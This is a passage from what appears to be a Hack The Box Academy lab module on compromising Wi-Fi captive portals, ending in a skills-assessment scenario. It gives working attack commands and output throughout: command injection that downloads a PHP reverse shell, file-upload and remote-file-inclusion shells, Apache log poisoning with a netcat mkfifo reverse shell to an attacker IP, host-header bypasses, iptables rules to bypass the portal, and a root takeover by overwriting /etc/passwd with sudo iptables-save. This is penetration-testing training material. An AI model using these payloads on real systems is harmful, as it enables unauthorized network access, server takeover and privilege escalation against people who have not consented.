$VERSION = "1.0";
$ip = '200.200.200.78';  // CHANGE THIS
$port = 4444;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;
</snip>
```

At this point, we might be able to transfer this reverse shell to the server. We need to start our listeners which consist of:

1. Our HTTP server that the target captive portal server will download this file from
2. Our netcat listener that will catch the reverse shell

```shell
python3 -m http.server 5555

Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:5555/) ...
```

```shell
nc -nvlp 4444 

Listening on 0.0.0.0 4444 
```

Next, we execute the following payload to download the reverse shell (rev.php) from our attacking machine and save it on the target system:

```payload
200.200.200.78;wget http://200.200.200.78:5555/rev.php
```

![Support ticket form for Inlane Lounge with fields filled: Name 'Generic', IP '200.200.200.78;wget http://200.200.200.78:5555/rev.phpl' (highlighted), Email 'admin@htb.coml', Phone Number '834934343', PNR Number '546', Message 'test', Browser 'Chrome'. Submit button at the bottom.](images/module-299-071.png)

After that, we use another payload to list the files and confirm that rev.php has been successfully uploaded:

```payload
200.200.200.78;ls
```

![Support ticket confirmation message: 'Thank you for raising the ticket, support team will reach out to you ASAP!' with file list: dashboard.php, index.php, login.php, rev.php, ticket.php, xss_driver.py.](images/module-299-072.png)

From the output, we can confirm that the reverse shell (rev.php) has been successfully uploaded to the target system.

Now, by visiting the URL where our reverse shell (rev.php) is hosted: `http://captive.htb.local/rev.php`, we trigger the payload, establishing a reverse shell connection to our attacking machine.


```shell
nc -nvlp 4444 

Listening on 0.0.0.0 4444 
Connection received on 200.200.200.1 50108
Linux Captive 5.4.0-204-generic #224-Ubuntu SMP Thu Dec 5 13:38:28 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 23:07:31 up  3:43,  0 users,  load average: 0.23, 0.19, 0.12
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data),27(sudo)
/bin/sh: 0: can't access tty; job control turned off

$ whoami
www-data
```


# Host Header Manipulation and File Upload Attacks

---

Captive portal systems can sometimes be susceptible to host header manipulation and file upload vulnerabilities due to misconfigurations or insufficient security controls. In this section, we will examine a poorly implemented captive portal that is vulnerable to both file upload attacks and host header manipulation. While real-world scenarios may differ, understanding these weaknesses is essential for identifying and mitigating similar vulnerabilities in security assessments.

---

# Host Header Manipulation

When fuzzing a captive portal web server, we might discover administrative endpoints like /server-status or encounter 403 Forbidden responses. In some cases, these restrictions can be bypassed using host header manipulation. Host Header Manipulation is a web security vulnerability that occurs when an attacker manipulates the Host header in an HTTP request to exploit how the server processes requests based on this value.

---

### Understanding the Host Header Bypass

Many web applications use the Host header to determine access control. If a site has virtual hosts configured, some pages might be restricted to specific hostnames. However, if the application relies solely on the Host header for access control, we can manipulate it to bypass restrictions.

---

#### Identify Restricted Endpoints

Using directory fuzzing (e.g. dirb, ffuf or gobuster), we may find 403 Forbidden responses on administrative paths such as:

- /server-status
- /admin
- /phpmyadmin
- /config

```shell
dirb http://captive.htb.local

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Tue Mar 11 14:19:47 2025
URL_BASE: http://captive.htb.local/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://captive.htb.local/ ----
+ http://captive.htb.local/admin (CODE:403|SIZE:282)                           
+ http://captive.htb.local/index.html (CODE:200|SIZE:870)                      
+ http://captive.htb.local/server-status (CODE:403|SIZE:282)                   
                                                                               
-----------------
END_TIME: Tue Mar 11 14:19:49 2025
DOWNLOADED: 4612 - FOUND: 3
```

---

#### Manipulate the Host Header

Modifying the Host header is a simple technique to trick the server into granting unauthorized access. One way to test this is with curl by setting the Host to `127.0.0.1`:

```shell
curl -H "Host: 127.0.0.1" http://captive.htb.local/admin
```

Alternatively, we can try `localhost` in the Host header to bypass restrictions or access internal service.

```shell
curl -H "Host: localhost" http://captive.htb.local/admin
```

---

#### Use Burp Suite for Testing

To launch Burp Suite:

- Click on `Applications` in the top-left corner.
- Select `Others` → `Burp Suite Community Edition`.

![Desktop menu open, highlighting Other > Burp Suite Community Edition.](images/module-299-075.png)

Capture the request to the restricted resource (e.g., /admin) using Burp Suite, send it to the Repeater tab, and modify the Host header as follows:

![HTTP request to /admin on host 200.200.200.1. Response: 403 Forbidden, indicating no permission to access the resource.](images/module-299-074.png)

Next, send the modified request and analyze the response. If the server processes the request differently (potentially granting access to restricted resources), it indicates a successful host header manipulation attack.

![HTTP request to /admin on host localhost. Response: 200 OK, indicating successful access.](images/module-299-073.png)


Other bypass variations to try:

```payloads
Host: localhost
Host: 127.0.0.1
Host: [server's internal hostname]
Host: 192.168.0.6 
```

Some applications also check `X-Forwarded-For`, `X-Forwarded-Host` or `X-Original-URL` headers:

```shell
curl -H "X-Forwarded-For: 127.0.0.1" http://captive.htb.local/server-status
```

```shell
curl -H "X-Forwarded-Host: 127.0.0.1" http://captive.htb.local/server-status
```

```shell
curl -H "X-Original-URL: /server-status" http://captive.htb.local/server-status
```

---

### When does this Vulnerability Occur?

This vulnerability can arise in multiple ways, but the two primary reasons a captive portal server may be susceptible to host header manipulation are as follows.

1. `Misconfigured Virtual Hosts`: If the Apache virtual host configuration permits access to the admin page based on a specific hostname, we may be able to bypass restrictions by modifying the Host header in our request. This vulnerability typically stems from human error when setting up captive portal systems.
2. `Incorrect DNS Configurations`: In environments using local domains, misconfigurations can sometimes allow unauthorized access through host header manipulation, leading to similar exploitation opportunities.


---


# File Upload Attacks

One of the most basic yet critical security flaws in web applications is an unrestricted file upload vulnerability. When a web app fails to validate file types, an attacker can upload malicious scripts, such as a web shell or reverse shell, and execute arbitrary commands on the server. To learn more about this attack, refer to the [File Upload Attacks](https://academy.hackthebox.com/module/details/136) module.

If a captive portal allows file uploads without any server-side validation, we can test it by attempting to upload a PHP reverse shell or a web shell.

Common upload endpoints include:

- /upload.php
- /profile/upload
- /attachments/submit

We can inspect the application's upload functionality using Burp Suite or by interacting directly with it.

![HTB-Guest Support page with file upload option and Submit button. No file selected.](images/module-299-078.png)

Before attempting to upload a malicious file, we need to identify the web framework used by the captive portal. This helps us choose the appropriate payload.

- If the portal runs PHP, we use a [PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell).
- If it runs Node.js, we use a [Node.js reverse shell](https://github.com/appsecco/vulnerable-apps/blob/master/node-reverse-shell/readme.md#the-nodejs-reverse-shell).

If the captive portal runs on a different web framework, we should research framework-specific exploits and reverse shell payloads.

For example:

- Python-based apps (Flask/Django) → Python reverse shell
- ASP.NET apps → ASPX reverse shell
- Java-based apps → JSP reverse shell

Identifying the framework helps us craft targeted payloads or find command injection techniques specific to that environment. To determine the framework, we can use tools like the [Wappalyzer extension](https://www.wappalyzer.com/apps/), which detects the technologies used by the web application.


![Login page for Hack The Box with Wappalyzer sidebar showing technologies: Apache HTTP Server, PHP, Ubuntu.](images/module-299-077.png)

Once identified, we can test whether the back-end server allows arbitrary file uploads by attempting to upload a web shell or reverse shell script. If successful, this can lead to full server exploitation.

To do so, we will write `<?php echo "Hello HTB";?>` to `test.php`, and try uploading it to the web application. Once the file is uploaded, we can verify if the upload was successful by visiting the file in a web browser. If we see the message `Hello HTB`, which we wrote in the PHP file, it confirms that the file was executed on the server.

![Text: Hello HTB](images/module-299-076.jpg)

This indicates that arbitrary PHP code execution is possible, allowing us to proceed with executing a web shell or reverse shell for further exploitation. Next, we can upload a [PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell).

Before uploading, we need to modify the script by updating the IP and port values to match our attacking machine. Open the script in a text editor and make the following changes:

```shell
nano shell.php
<snip>
$ip = '200.200.200.62';  // CHANGE THIS TO ATTACKER'S IP
$port = 4444;          // CHANGE THIS TO ATTACKER'S PORT
</snip>
```

![File upload dialog showing "shell.php" selected, size 1.3 kB, type Program.](images/module-299-079.jpg)

Once the reverse shell script is successfully uploaded, we trigger it by visiting the uploaded file in a browser. This action executes the script, establishing a connection back to our attacking machine.

At this point, if everything is set up correctly, we should receive a shell on our listener.

```shell
nc -nlvp 4444 

listening on [any] 4444 ...
Connection received on 200.200.200.1 50108

Linux Captive 5.4.0-204-generic #224-Ubuntu SMP Thu Dec 5 13:38:28 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 23:07:31 up  3:43,  0 users,  load average: 0.23, 0.19, 0.12
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data),27(sudo)
/bin/sh: 0: can't access tty; job control turned off

$ whoami
www-data
```



In the next section, we will explore an example of file inclusion for captive portal servers that might allow us to achieve command and control capabilities over these servers. Doing so, we might be able to tunnel or port forward to grant ourselves a permanent exception into the legitimate network.


# File Inclusion and Granting our own Exception

---

In some cases, more advanced captive portal servers include widgets such as weather updates or the time of day. These features can sometimes introduce inclusion-based vulnerabilities similar to those found in other web servers. To learn more about this attack, refer to the [File Inclusion](https://academy.hackthebox.com/module/details/23) module.

In this section, we will explore two examples of inclusion vulnerabilities, along with a visudo misconfiguration related to iptables.

---

## Local File Inclusion

Local File Inclusion (LFI) is a vulnerability that allows an attacker to include and execute files on a web server by manipulating input parameters. This often happens when user input is used to dynamically load files without proper validation.

Suppose we navigate to a captive portal's web page and observe the following:

![Hack The Box login page for HTB-Guest with fields for username and password. Current time: 06:41 AM.](images/module-299-081.png)

We might notice that the page is loading a local file, such as a time widget displaying the system time. To test for Local File Inclusion (LFI), we can attempt to load the /etc/passwd file by modifying the URL or request parameters.


`http://192.168.0.6/login.php?file=/../../../../../etc/passwd`

![Hack The Box login page for HTB-Guest with username and password fields. Displays user account details like root and admin.](images/module-299-080.png)

This works because the server dynamically includes files based on user input without proper validation or sanitization. Let's break it down using the first code block:

```php
<?php
if (isset($_GET['file']) && !empty($_GET['file'])) {
        $file = $_GET['file'];
} else {
        $file = 'Time-Widget.php';
}
require $file;
?>
```

Here, if a file parameter is provided in the URL (e.g., http://example.com/index.php?file=../../etc/passwd), the server will attempt to include and execute that file. If no file is specified, it defaults to Time-Widget.php. This allows Local File Inclusion (LFI) attacks by referencing system files like /etc/passwd.

In some cases, the vulnerable code might look like this:

```php
<?php include($_GET['file'].".php"); ?>
```

This variation restricts file inclusion to .php files, preventing direct access to system files like /etc/passwd. However, attackers can still exploit it by uploading their own malicious .php file or attempting null byte injection (if the server is running an older PHP version that does not properly handle null bytes).

`http://192.168.0.6/login.php?file=/../../../../../etc/passwd%00`


Traditionally, Local File Inclusion (LFI) vulnerabilities can be leveraged in combination with other weaknesses to escalate an attack. Two common techniques used alongside LFI are:

1. `Log Contamination` – Injecting malicious input into server logs and then including those logs via LFI to execute code.
2. `File Upload Vulnerability` – Uploading a malicious file and including it via LFI to gain code execution.

In this example, we will explore log contamination by targeting the Apache access log to achieve command execution.

We begin by navigating to: `http://192.168.0.6/login.php?file=../../../var/log/apache2/access.log`

![Server log entries showing HTTP requests from IP addresses 192.168.0.32 to 192.168.0.35, accessing various files with Mozilla Firefox on Windows.](images/module-299-082.png)

This forces the web server to display its access log. If the log file is included successfully, we should see HTTP requests made to the server, including our own request. Our goal is to inject PHP code into the logs and then include that log file through LFI to execute the payload.

If the Apache access log successfully renders on the webpage, it indicates that the server has misconfigured permissions on the /var/log/apache2/ directory. Typically, Apache logs are readable only by root, preventing unauthorized access. However, if the web server’s process (www-data) has read access, we can retrieve log contents. If it has write access, we can inject malicious payloads into the log file.

---

### Contaminating the Access Log

Since web requests are automatically logged, we can inject PHP code into the log file by sending an invalid HTTP request. When this log file is later included via LFI, the PHP code executes.

We send a malformed HTTP request with embedded PHP code:

```shell
nc 192.168.0.6 80

<?php echo `whoami`; ?>

HTTP/1.1 400 Bad Request
```
Since this request format is invalid, Apache logs it as an error. However, the injected PHP payload gets written into the log file.

Now, if we visit: `http://192.168.0.6/login.php?file=../../../var/log/apache2/access.log`, we should see the output of `whoami` displayed on the page, it confirms that we have command execution.

![Hack The Box login page for HTB-Guest with username and password fields. Displays a log entry from IP 192.168.0.19 with a 400 error.](images/module-299-083.png)

This vulnerability allows an attacker to escalate from LFI to Remote Code Execution (RCE), enabling full control over the target system.


We could as well validate this with the `ifconfig` command.

```shell
nc 192.168.0.6 80

<?php echo `ifconfig`; ?>

HTTP/1.1 400 Bad Request
Server: Apache/2.4.56 (Debian)
Content-Length: 301
Connection: close
Content-Type: text/html; charset=iso-8859-1

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.56 (Debian) Server at 127.0.1.1 Port 80</address>
</body></html>
```

Upon navigating back to the webpage we should notice the output of the ifconfig command. With this, we should be able to get a reverse shell with no problem.

![Network interface statistics showing RX and TX packets, errors, and collisions for Ethernet and loopback interfaces. Login fields for username and password below.](images/module-299-084.png)


If the target web server has Netcat installed, we can escalate Local File Inclusion (LFI) to a Remote Code Execution (RCE) attack by injecting a reverse shell into the Apache access log. This would allow us to gain a foothold on the captive portal web server.

Since Apache logs invalid HTTP requests, we can inject a Netcat reverse shell payload into the log by sending an invalid request.

```shell
nc 192.168.0.6 80

<?php echo `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.0.19 4444 >/tmp/f`; ?>

HTTP/1.1 400 Bad Request
```

This command logs a malformed HTTP request containing PHP code. If the log file is later included through LFI, the payload will execute and establish a reverse shell.


Before triggering the payload, we must start a listener on our attack machine:

```shell
nc -nlvp 4444

listening on [any] 4444 ...
```

Netcat is now waiting for an incoming connection from the target.

To execute the payload, we navigate to the vulnerable LFI endpoint: `http://192.168.0.6/login.php?file=../../../var/log/apache2/access.log`

If successful, the target server will execute the reverse shell command and connect back to our listener.

```shell
nc -nlvp 4444      

listening on [any] 4444 ...
connect to [192.168.0.19] from (UNKNOWN) [192.168.0.6] 59710

whoami
www-data
```

---

## Remote File Inclusion

Remote File Inclusion (RFI) is a vulnerability that allows an attacker to inject and execute remote files (such as malicious scripts) on a web server. This typically occurs when an application dynamically includes files based on user input without proper validation.

If the target is vulnerable to Remote File Inclusion (RFI), we can load and execute a malicious PHP script from our attack machine. To do this, we first need to host the malicious file and then trick the server into executing it.

We first need to host the PHP reverse shell script from [pentestmonkey’s](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php) repository. Before doing so, we must modify the script to include our attacking machine’s IP address and port.

Open the script in a text editor and update the IP and port values:

```shell
nano php-reverse-shell.php
<snip>
$ip = '192.168.0.19';  // CHANGE THIS TO ATTACKER'S IP
$port = 4444;          // CHANGE THIS TO ATTACKER'S PORT
</snip>
```

Before delivering the payload, we need to start a listener on our attacking machine to catch the incoming connection.

```shell
nc -nlvp 4444

listening on [any] 4444 ...
```

We will serve the modified PHP reverse shell using Python’s built-in web server.

```shell
python3 -m http.server 3333

Serving HTTP on 0.0.0.0 port 3333 (http://0.0.0.0:3333/) ...
```


Now, we navigate to the captive portal and force it to include our malicious file: `http://192.168.0.6/login.php?file=http://192.168.0.19:3333/php-reverse-shell.php`

Once the server includes our file, our listener should receive a connection:

```shell
nc -nlvp 4444             

listening on [any] 4444 ...
connect to [192.168.0.19] from (UNKNOWN) [192.168.0.6] 43618
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
```

---

## Granting Exception

At this point, we have successfully exploited Remote File Inclusion (RFI) to gain a reverse shell on the target web server. We can now explore privilege escalation techniques or bypass the captive portal’s authentication system entirely.

A common misconfiguration in some captive portal applications involves improper visudo settings. Specifically, www-data may have permission to execute the iptables command as a sudoer without requiring a password. This misconfiguration makes it much easier to manipulate firewall rules directly through a PHP script.

We can check for this vulnerability by running the following command:

```shell
sudo -l

Matching Defaults entries for www-data on Captive:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on Captive:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: /usr/bin/sudo -l
    (ALL) NOPASSWD: /sbin/iptables-save
    (ALL) NOPASSWD: /sbin/iptables
```

If www-data has unrestricted access to `iptables`, we can leverage this to modify network rules and extend our access. If we find that www-data can execute iptables without requiring a password, we may be able to create our own exception. Before doing so, we should gather information about the captive portal’s network interfaces to determine the correct forwarding rules.

We can list the available network interfaces using:

```shell
ifconfig

eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.0.6  netmask 255.255.255.0  broadcast 192.168.0.255
        inet6 fe80::13c4:77b5:257f:3881  prefixlen 64  scopeid 0x20<link>
        ether c8:d9:d2:7c:a1:ca  txqueuelen 1000  (Ethernet)
        RX packets 15073  bytes 1490246 (1.4 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 12653  bytes 1857062 (1.7 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
        device interrupt 127  base 0x9000
wlan0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 7a:d6:b6:67:f2:a8  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Then, we can create a forwarding rule that allows traffic to bypass the captive portal by specifying our IP address:

```shell
sudo iptables -A FORWARD -s <our-ip> -j ACCEPT
```

For added persistence, we can manually assign ourselves a static IP when connecting to the network. This ensures that our forwarding rule remains effective even if the network attempts to reassign IP addresses dynamically.

```shell
sudo iptables -A FORWARD -i wlan0 -o eth0 -s 192.168.0.19 -j ACCEPT
```

---

### Performing Privilege Escalcation

Since both `iptables` and `iptables-save` can be executed as sudo without a password, we can leverage this misconfiguration for privilege escalation and gain root access. A detailed breakdown of this method is available in this [blog post](https://www.shielder.com/blog/2024/09/a-journey-from-sudo-iptables-to-local-privilege-escalation/). We can exploit the ability to run `iptables-save` as sudo to edit the `/etc/passwd` file and replace the root password hash, effectively escalating our privileges to root.

We create a new password hash for password `toor` using OpenSSL:

```shell
openssl passwd toor

$1$UnY3zxK5$zXR2dgAYm0YBR9fkNZZW10
```

Next, we execute the following three commands to embed the root password hash as a comment in the iptables rule. Later, we will use iptables-save to write this data into /etc/passwd, effectively granting us root access. 

```shell
bash
sudo iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'\nroot:$1$UnY3zxK5$zXR2dgAYm0YBR9fkNZZW10:0:0:root:/root:/bin/bash\n'
sudo iptables -S
-P INPUT ACCEPT
-P FORWARD ACCEPT
-P OUTPUT ACCEPT
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i lo -m comment --comment "
root:$1$UnY3zxK5$zXR2dgAYm0YBR9fkNZZW10:0:0:root:/root:/bin/bash
" -j ACCEPT
```

- The `bash` ensures we are in a Bash shell.
- The `--comment` flag in iptables command is used to insert the new root password hash into the iptables rule.
- The `iptables -S`, lists all iptables rules, allowing us to confirm that our comment (which includes the root hash) has been added successfully in a new line.


Now, we execute the following command to save the modified iptables rules, effectively overwriting /etc/passwd with our injected root password hash:

```shell
sudo iptables-save -f /etc/passwd
```

We can verify that our attack was successful by checking the contents of the /etc/passwd file. If everything worked as intended, the file should now contain our injected root hash along with the iptables rules.

```shell
cat /etc/passwd

# Generated by iptables-save v1.8.7 on Thu Mar 13 19:43:59 2025
*filter
:INPUT ACCEPT [0:0]
:FORWARD ACCEPT [0:0]
:OUTPUT ACCEPT [0:0]
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i htb0 -j ACCEPT
-A INPUT -i lo -m comment --comment "
root:$1$UnY3zxK5$zXR2dgAYm0YBR9fkNZZW10:0:0:root:/root:/bin/bash
" -j ACCEPT
```

After this, we can use the following command to login as root:

```shell
su root

password: toor
```

At this point, we should have full control over the system.


# Bypassing Wi-Fi Captive Portals - Skills Assessment

---

## Scenario

---

`Inlane Airlines`, a prominent and well-recognized airport, has hired you to conduct a Wi-Fi penetration test on their captive portals. With an increasing number of users accessing the airport’s open Wi-Fi, the CISO is concerned about potential security vulnerabilities in the captive portal. Your task is to assess, exploit, and bypass the captive portals used in their Wi-Fi networks, identifying weaknesses that could be leveraged by an attacker.

Harness the Wi-Fi Captive Portal attack techniques you learned in this module to disclose all security vulnerabilities.

---


## In-Scope Targets

| **SSID** | **Captive URL** | **Description** |
| --------------|-------------------|-------------------|
| `Inlane-Guest` | [https://inlaneairlines.local](https://inlaneairlines.local) | `Inlane Airlines Guest Wi-Fi` |
| `Inlane-Internal-Wifi`   | [http://inlaneairlines.internal.local](http://inlaneairlines.internal.local) | `Inlane Airlines Internal Corporate Wi-Fi` |

---

### Captive Portal for Wi-Fi Network 'Inlane-Guest'

![Inlane Airlines Wi-Fi Captive Portal Login with fields for username and password. Language selection dropdown and login button. Terms and conditions agreement below.](images/module-299-086.png)

---
	 
### Captive Portal for Wi-Fi Network 'Inlane-Internal-Wifi'

![Welcome to Enterprise WiFi. Network: Enterprise_WiFi, IP: 172.27.0.61, Session: 30 Minutes. Terms of Use agreement. Proceed button.](images/module-299-085.png)

---


<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait for 2 minutes after the target spawns before connecting.
</div>
<br>

---

Apply the skills learned in this module to compromise all Wi-Fi networks present in the client environment and submit the relevant flags to complete the skills assessment.


